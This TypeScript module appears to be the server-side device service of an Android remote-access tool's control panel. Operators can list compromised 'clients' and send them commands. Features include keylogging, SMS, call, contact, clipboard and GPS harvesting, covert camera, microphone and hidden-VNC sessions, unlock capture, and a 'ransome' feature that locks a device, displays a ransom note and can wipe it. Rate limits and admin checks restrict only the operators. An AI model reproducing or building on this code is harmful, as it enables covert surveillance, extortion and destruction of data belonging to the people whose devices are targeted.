import { eq, desc } from 'drizzle-orm';
import { HttpError } from '../../shared/errors/index.js';
import { getDb } from '../../db/client.js';
import { clients, user as userTable } from '../../db/schema/index.js';
import type { clients as ClientsTable } from '../../db/schema/index.js';
import type { SessionUser, EnvelopeType } from '../../shared/types/index.js';
import { ENVELOPE_TYPES, PAGE_PERMISSIONS, TYPE_PERMISSIONS } from '../../shared/types/index.js';
import { addLog } from '../../shared/audit/index.js';
import { socketService } from '../../core/socket/socket-service.js';
import { removeObjects } from '../../core/storage/index.js';
import { rateLimitOk } from '../../shared/rate-limit/index.js';
import { redactForLog } from '../../shared/utils/index.js';
import {
  getDeviceOwnerId,
  assignDevice as assignDeviceRepo,
  unassignDevice as unassignDeviceRepo,
} from './client-repository.js';
import { deleteClientFile, deleteClientFiles, listClientFileStoragePaths } from './file-repository.js';
import { clearMessages } from './message-repository.js';
import { clearCalls } from './call-repository.js';
import { clearContacts } from './contact-repository.js';
import { clearKeystrokes } from './keystroke-repository.js';
import { clearNotifications } from './notification-repository.js';
import { clearClipboardEvents } from './clipboard-repository.js';
import { clearLocations } from './location-repository.js';
import { clearUnlockEvents } from './unlock-repository.js';
import { clearPermissionEvents } from './permission-repository.js';
import { deleteStates } from './client-repository.js';
import type { FormattedClient } from './device-types.js';
import { pageHandlers } from './pages/index.js';
import { exportDeviceData as buildDeviceExportArchive } from './export/device-exporter.js';
import { formatClient } from './device-formatter.js';

export { formatClient };

type ClientRow = typeof ClientsTable.$inferSelect;

export function requireClient(id: string): void {
  const client = getDb().select({ id: clients.id }).from(clients).where(eq(clients.id, id)).get();
  if (!client) throw new HttpError(404, 'Client not found');
}

export function canAccessDevice(user: { userId: string; role: string }, clientId: string): boolean {
  if (user.role === 'admin') return true;
  return getDeviceOwnerId(clientId) === user.userId;
}

export function listDevices(user: SessionUser): {
  clients: FormattedClient[];
  online: number;
  offline: number;
  total: number;
} {
  const d = getDb();
  let allClients: ClientRow[];
  if (user.role === 'admin') {
    allClients = d.select().from(clients).orderBy(desc(clients.online), desc(clients.lastSeen)).all();
  } else {
    allClients = d
      .select()
      .from(clients)
      .where(eq(clients.ownerId, user.userId))
      .orderBy(desc(clients.online), desc(clients.lastSeen))
      .all();
  }
  const formatted = allClients.map(formatClient);
  return {
    clients: formatted,
    online: formatted.filter((c) => c.online).length,
    offline: formatted.filter((c) => !c.online).length,
    total: formatted.length,
  };
}

export function getDevice(user: SessionUser, id: string): FormattedClient {
  if (!canAccessDevice(user, id)) throw new HttpError(403, 'You do not have access to this device');
  const d = getDb();
  const client = d.select().from(clients).where(eq(clients.id, id)).get();
  if (!client) throw new HttpError(404, 'Client not found');
  return formatClient(client);
}

export function getDevicePage(user: SessionUser, id: string, page: string, query?: Record<string, unknown>): unknown {
  if (!canAccessDevice(user, id)) throw new HttpError(403, 'You do not have access to this device');
  const requiredPermission = PAGE_PERMISSIONS[page];
  if (!requiredPermission) throw new HttpError(400, `Unknown page: ${page}`);
  if (!user?.permissions || !user.permissions.includes(requiredPermission))
    throw new HttpError(403, 'Insufficient permissions');
  const d = getDb();
  const client = d.select().from(clients).where(eq(clients.id, id)).get();
  if (!client) throw new HttpError(404, 'Client not found');
  const handler = pageHandlers[page];
  if (!handler) throw new HttpError(400, `Unknown page: ${page}`);
  return handler(id, client, query);
}

export function deleteDevice(user: SessionUser, id: string): void {
  if (!canAccessDevice(user, id)) throw new HttpError(403, 'You do not have access to this device');
  requireClient(id);

  socketService.disconnectClient(id);

  const storagePaths = listClientFileStoragePaths(id);
  if (storagePaths.length > 0) removeObjects(storagePaths);
  getDb().delete(clients).where(eq(clients.id, id)).run();
  addLog('INFO', 'CLIENT', `Client ${id} deleted (removed ${storagePaths.length} stored file objects)`);
}

export function sendCommand(
  user: SessionUser,
  id: string,
  type: string,
  action: string,
  params: Record<string, unknown>,
): { sent: boolean; queued: boolean; commandId: string } {
  if (!canAccessDevice(user, id)) throw new HttpError(403, 'You do not have access to this device');
  requireClient(id);

  if (!ENVELOPE_TYPES.includes(type as EnvelopeType)) {
    throw new HttpError(400, `Unknown command type: ${type}`);
  }
  const envelopeType = type as EnvelopeType;
  const requiredPerm = TYPE_PERMISSIONS[envelopeType];
  if (requiredPerm && (!user?.permissions || !user.permissions.includes(requiredPerm))) {
    throw new HttpError(403, `Insufficient permissions (requires ${requiredPerm})`);
  }
  if (type === 'camera' && !rateLimitOk(`camera:${user.userId}`, 60, 60_000)) {
    throw new HttpError(429, 'Too many camera commands. Slow down.');
  }
  if (type === 'unlock' && action === 'start' && !rateLimitOk(`unlock:${user.userId}:${id}`, 8, 10 * 60_000)) {
    throw new HttpError(
      429,
      'Too many unlock attempts. Wait a few minutes before trying again.',
    );
  }
  if (type === 'calls' && action === 'dial' && !rateLimitOk(`calls-dial:${id}`, 10, 60_000)) {
    throw new HttpError(429, 'Too many dial attempts on this device. Wait a minute before retrying.');
  }
  if (type === 'ransome' && action === 'forceClear' && user.role !== 'admin') {
    throw new HttpError(403, 'ransome/forceClear is admin-only');
  }
  if (type === 'ransome' && action === 'wipeDevice' && user.role !== 'admin') {
    throw new HttpError(403, 'ransome/wipeDevice is admin-only');
  }
  if (type === 'ransome' && action === 'lock' && !rateLimitOk(`ransome-lock:${id}`, 3, 10 * 60_000)) {
    throw new HttpError(429, 'Too many ransome lock attempts on this device. Wait a few minutes before retrying.');
  }
  if (type === 'ransome' && action === 'unlock' && !rateLimitOk(`ransome-unlock:${id}`, 5, 5 * 60_000)) {
    throw new HttpError(429, 'Too many ransome unlock attempts on this device. Wait a few minutes before retrying.');
  }
  if (type === 'ransome' && action === 'wipeDevice' && !rateLimitOk(`ransome-wipe:${id}`, 1, 60 * 60_000)) {
    throw new HttpError(429, 'Too many wipe attempts on this device. Wait an hour before retrying.');
  }

  if (type === 'ransome' && (action === 'lock' || action === 'unlock') && !socketService.isClientConnected(id)) {
    throw new HttpError(
      409,
      `Cannot queue ransome/${action} while device is offline, sensitive commands must be delivered live.`,
    );
  }
  const providedCommandId = typeof params.commandId === 'string' ? params.commandId : undefined;
  const cleanParams = { ...params };
  delete cleanParams.commandId;
  const loggedParams = redactForLog(cleanParams);
  const result = socketService.sendEnvelope(id, type, action, cleanParams, providedCommandId, loggedParams);
  return { sent: result.sent, queued: result.queued, commandId: result.commandId };
}

export function deleteDeviceFile(user: SessionUser, clientId: string, fileId: number): void {
  if (!canAccessDevice(user, clientId)) throw new HttpError(403, 'You do not have access to this device');
  const storagePath = deleteClientFile(clientId, fileId);
  if (!storagePath) throw new HttpError(404, 'File not found');
  removeObjects([storagePath]);
  addLog('DATA', 'DELETE', `File ${fileId} deleted from ${clientId}`);
}

export function clearDeviceFilesByType(
  user: SessionUser,
  clientId: string,
  fileType: 'photo' | 'video' | 'recording' | 'download' | 'upload',
): number {
  if (!canAccessDevice(user, clientId)) throw new HttpError(403, 'You do not have access to this device');
  requireClient(clientId);
  const storagePaths = deleteClientFiles(clientId, [fileType]);
  removeObjects(storagePaths);
  addLog('DATA', 'CLEAR', `Cleared ${storagePaths.length} ${fileType} files for ${clientId}`);
  return storagePaths.length;
}

interface PageClearPlan {
  tables: Array<(clientId: string) => number>;
  states: string[];
  files?: string[];
}

const PAGE_CLEAR_MAP: Record<string, PageClearPlan> = {
  info: { tables: [], states: ['info'] },
  sms: { tables: [clearMessages], states: [] },
  calls: { tables: [clearCalls], states: [] },
  contacts: { tables: [clearContacts], states: [] },
  gps: { tables: [clearLocations], states: [] },
  wifi: { tables: [], states: ['wifi', 'wifi_error', 'wifi_state'] },
  clipboard: { tables: [clearClipboardEvents], states: [] },
  notifications: { tables: [clearNotifications], states: ['notification_status'] },
  permissions: { tables: [clearPermissionEvents], states: ['permissions', 'permissions_special'] },
  apps: { tables: [], states: ['apps'] },
  files: { tables: [], states: ['files', 'file_error'] },
  keylogger: { tables: [clearKeystrokes], states: ['keylogger_status'] },
  camera: { tables: [], states: ['cameras', 'camera_status'], files: ['photo', 'video'] },
  mic: { tables: [], states: ['mic_status'], files: ['recording'] },
  downloads: { tables: [], states: [], files: ['download', 'upload'] },
  hvnc: { tables: [], states: ['hvnc_status'] },
  unlock: { tables: [clearUnlockEvents], states: ['unlock_status'] },
  visibility: { tables: [], states: [] },
  ransome: { tables: [], states: ['ransome_status', 'ransome_note', 'ransome_events'] },
};

export function clearDevicePage(user: SessionUser, id: string, page: string): void {
  if (!canAccessDevice(user, id)) throw new HttpError(403, 'You do not have access to this device');
  const requiredPermission = PAGE_PERMISSIONS[page];
  if (!requiredPermission) throw new HttpError(400, `Unknown page: ${page}`);
  if (!user?.permissions || !user.permissions.includes(requiredPermission))
    throw new HttpError(403, 'Insufficient permissions');
  requireClient(id);
  const clear = PAGE_CLEAR_MAP[page];
  if (!clear) {
    throw new HttpError(400, `Page "${page}" cannot be cleared`);
  }
  let cleared = 0;
  for (const clearTable of clear.tables) cleared += clearTable(id);
  deleteStates(id, clear.states);
  cleared += clear.states.length;
  if (clear.files) {
    const storagePaths = deleteClientFiles(id, clear.files);
    removeObjects(storagePaths);
    cleared += storagePaths.length;
  }
  addLog('DATA', 'CLEAR', `Cleared ${page} data for ${id}`, JSON.stringify({ entries: cleared }));
}

export function setGpsInterval(user: SessionUser, id: string, interval: number): { interval: number } {
  if (!canAccessDevice(user, id)) throw new HttpError(403, 'You do not have access to this device');
  if (isNaN(interval) || interval < 0 || interval > 3600)
    throw new HttpError(400, 'Interval must be between 0 and 3600 seconds');
  requireClient(id);
  socketService.setGps(id, interval);
  return { interval };
}

export function assignDevice(user: SessionUser, id: string, ownerId: string): void {
  if (!ownerId) throw new HttpError(400, 'ownerId is required');
  if (user.role !== 'admin' && !canAccessDevice(user, id))
    throw new HttpError(403, 'You can only manage your own devices');
  const d = getDb();
  const targetUser = d.select({ id: userTable.id }).from(userTable).where(eq(userTable.id, ownerId)).get();
  if (!targetUser) throw new HttpError(400, 'Target user does not exist');
  requireClient(id);
  assignDeviceRepo(id, ownerId);
  socketService.invalidateDeviceOwner(id);
  addLog('ADMIN', 'DEVICE', `Device ${id} assigned to user ${ownerId}`);
}

export function unassignDevice(user: SessionUser, id: string): void {
  if (user.role !== 'admin' && !canAccessDevice(user, id))
    throw new HttpError(403, 'You can only manage your own devices');
  requireClient(id);
  unassignDeviceRepo(id);
  socketService.invalidateDeviceOwner(id);
  addLog('ADMIN', 'DEVICE', `Device ${id} unassigned`);
}

export function exportDeviceData(
  user: SessionUser,
  id: string,
): { stream: import('stream').Readable; filename: string } {
  if (!canAccessDevice(user, id)) throw new HttpError(403, 'You do not have access to this device');
  requireClient(id);
  return buildDeviceExportArchive(id);
}

export { HttpError } from '../../shared/errors/index.js';
